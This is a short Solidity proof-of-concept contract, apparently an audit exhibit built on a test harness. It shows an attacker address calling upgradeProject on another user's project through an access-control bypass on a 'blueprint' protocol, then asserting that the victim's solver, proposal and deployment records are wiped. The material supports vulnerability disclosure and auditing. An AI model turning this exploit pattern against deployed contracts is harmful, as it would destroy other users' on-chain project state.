// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    bytes32 internal constant PID = keccak256("victim-project");

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupVictimProject();

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", PID);
        bool ok = _bypass("arbitraryUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 proposalId, bytes32[] memory depIds) = blueprint.getProjectInfo(PID);
        assertEq(solver, address(0), "solver not reset");
        assertEq(proposalId, bytes32(0), "proposal not reset");
        assertEq(depIds.length, 0, "deployment list not reset");
    }

    function _setupVictimProject() private {
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(PID, "base64RecParam", "https://server");
        (, bytes32 proposalId,) = blueprint.getProjectInfo(PID);
        assertTrue(proposalId != bytes32(0), "setup failed");
    }
}
